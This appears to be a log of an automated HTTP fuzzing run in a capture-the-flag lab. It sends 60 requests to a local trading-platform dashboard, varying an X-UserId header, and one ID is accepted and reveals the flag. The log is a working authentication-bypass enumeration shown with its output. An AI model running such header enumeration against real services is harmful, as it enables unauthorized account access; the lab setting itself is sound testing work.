# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MohglF0Q87FgM3outwpWa8fbVX
- **Identifier**: enum_uid_wider

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
https: "no"
keyword: Welcome
max-body-size: 4096
max-requests: 60
method: GET
packet: "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: {{params::row(v)}}\r\n\r\n"
query: {}
redirect-times: 3
runtime_id: 10e1ab01-37ac-438e-bdd5-4a58f13ee8a9
timeout: 10
variables:
    v:
        - "10041"
        - "10042"
        - "10043"
        - "10044"
        - "10045"
        - "10046"
        - "10047"
        - "10048"
        - "10049"
        - "10050"
        - "10051"
        - "10052"
        - "10053"
        - "10054"
        - "10055"
        - "10056"
        - "10057"
        - "10058"
        - "10059"
        - "10060"
        - "10061"
        - "10062"
        - "10063"
        - "10064"
        - "10065"
        - "10066"
        - "10067"
        - "10068"
        - "10069"
        - "10070"
        - "10071"
        - "10072"
        - "10073"
        - "10074"
        - "10075"
        - "10076"
        - "10077"
        - "10078"
        - "10079"
        - "10080"
        - "1337"
        - "31337"
        - "1338"
        - "7331"
        - "1234"
        - "4242"
        - "8888"
        - "9999"
        - "42"
        - "1"
        - "2"
        - "3"
        - "100"
        - "1000"
        - "10000"
        - "99999"
        - "100000"
        - "5"
        - "10"
        - "20"
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 45,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "Welcome",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10041\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10041)",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2883414038.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10041)",
      "response_received": true,
      "response_size": 299,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32770/dashboard"
    },
    {
      "artifact_error": null,
      "body_size": 45,
      "duration_ms": 10,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "Welcome",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10042\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10042)",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-668077468.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10042)",
      "response_received": true,
      "response_size": 299,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32770/dashboard"
    },
    {
      "artifact_error": null,
      "body_size": 45,
      "duration_ms": 9,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "Welcome",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10043\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10043)",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-948426023.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10043)",
      "response_received": true,
      "response_size": 299,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32770/dashboard"
    },
    {
      "artifact_error": null,
      "body_size": 45,
      "duration_ms": 12,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "Welcome",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10044\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10044)",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1443418170.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10044)",
      "response_received": true,
      "response_size": 299,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32770/dashboard"
    },
    {
      "artifact_error": null,
      "body_size": 45,
      "duration_ms": 13,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "Welcome",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10045\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10045)",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-874625253.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10045)",
      "response_received": true,
      "response_size": 299,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32770/dashboard"
    },
    {
      "artifact_error": null,
      "body_size": 45,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "Welcome",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10046\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10046)",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2521034687.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10046)",
      "response_received": true,
      "response_size": 299,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32770/dashboard"
    },
    {
      "artifact_error": null,
      "body_size": 45,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "Welcome",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10047\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10047)",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4182366416.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10047)",
      "response_received": true,
      "response_size": 299,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32770/dashboard"
    },
    {
      "artifact_error": null,
      "body_size": 45,
      "duration_ms": 10,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "Welcome",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10048\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10048)",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1106589609.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10048)",
      "response_received": true,
      "response_size": 299,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32770/dashboard"
    },
    {
      "artifact_error": null,
      "body_size": 45,
      "duration_ms": 13,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 9,
      "keyword": "Welcome",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10049\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10049)",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1626138558.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10049)",
      "response_received": true,
      "response_size": 299,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32770/dashboard"
    },
    {
      "artifact_error": null,
      "body_size": 45,
      "duration_ms": 12,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 10,
      "keyword": "Welcome",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10050\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10050)",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4192172274.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10050)",
      "response_received": true,
      "response_size": 299,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32770/dashboard"
    },
    {
      "artifact_error": null,
      "body_size": 45,
      "duration_ms": 12,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 11,
      "keyword": "Welcome",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10051\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10051)",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2867150824.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 45\r\n\r\nAuthentication Failed: invalid UserID (10051)",
      "response_received": true,
      "response_size": 299,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32770/dashboard"
    },
    {
      "artifact_error": null,
      "body_size": 1896,
      "duration_ms": 16,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 12,
      "keyword": "Welcome",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  50 |                 \u003ch2 class=\"text-center mb-4\"\u003eDashboard\u003c/h2\u003e\n  51 |                 \u003cdiv class=\"card\"\u003e\n  52 |                     \u003cdiv class=\"card-body\"\u003e\n  53 \u003e                         \u003ch5 class=\"card-title\"\u003eWelcome, Flag \u0026#34;flag{59347331-8678-4dab-a060-ac47807b71a5}\u0026#34;\u003c/h5\u003e\n                                                       ^~~~~~~~                                                              \n  54 |                         \u003cp class=\"card-text\"\u003eThis is your dashboard.\u003c/p\u003e\n  55 |                     \u003c/div\u003e\n  56 |                 \u003c/div\u003e\n"
      ],
      "path": "/dashboard",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32770\r\nUser-Agent: Mozilla/5.0\r\nX-UserId: 10052\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 07:15:43 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 1896\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eDashboard - Trading Platform\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #2c3e50;\n            color: #ffffff;\n        }\n        .card {\n            background-color: #34495e;\n            color: #ffffff;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-dark bg-dark\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003ca class=\"navbar-brand\" href=\"#\"\u003eTrading Platform\u003c/a\u003e\n            \u003cbutton class=\"navbar-toggler\" type=\"button\" data-toggle=\"collapse\" data-target=\"#navbarNav\" aria-controls=\"navbarNav\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n            \u003c/button\u003e\n            \u003cdiv class=\"collapse navbar-collapse\" id=\"navbarNav\"\u003e\n                \u003cul class=\"navbar-nav ml-auto\"\u003e\n                    \u003cli class=\"nav-item\"\u003e\n                        \u003cform action=\"/logout\" method=\"post\"\u003e\n                            \u003cbutton type=\"submit\" class=\"btn btn-success\"\u003eLogout\u003c/button\u003e\n                        \u003c/form\u003e\n                    \u003c/li\u003e\n                \u003c/ul\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/nav

... [truncated 43572 tokens, 166200 bytes and 4049 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Authentication Failed: invalid UserID (10076)
Keyword Match: not found

--- Request #37 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 45 bytes
Duration: 12ms
request #37 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 10077


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1377672168.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Authentication Failed: invalid UserID (10077)
Keyword Match: not found

--- Request #38 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 45 bytes
Duration: 13ms
request #38 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 10078


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1431585366.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Authentication Failed: invalid UserID (10078)
Keyword Match: not found

--- Request #39 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 45 bytes
Duration: 12ms
request #39 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 10079


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3981662138.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Authentication Failed: invalid UserID (10079)
Keyword Match: not found

--- Request #40 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 45 bytes
Duration: 12ms
request #40 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 10080


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2979610423.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Authentication Failed: invalid UserID (10080)
Keyword Match: not found

--- Request #41 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 44 bytes
Duration: 14ms
request #41 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 1337


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-615848523.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 44

Authentication Failed: invalid UserID (1337)
Keyword Match: not found

--- Request #42 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 45 bytes
Duration: 8ms
request #42 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 31337


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3562744370.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Authentication Failed: invalid UserID (31337)
Keyword Match: not found

--- Request #43 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 44 bytes
Duration: 13ms
request #43 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 1338


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1622135746.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 44

Authentication Failed: invalid UserID (1338)
Keyword Match: not found

--- Request #44 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 44 bytes
Duration: 12ms
request #44 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 7331


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3542189892.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 44

Authentication Failed: invalid UserID (7331)
Keyword Match: not found

--- Request #45 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 44 bytes
Duration: 12ms
request #45 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 1234


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4047105089.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
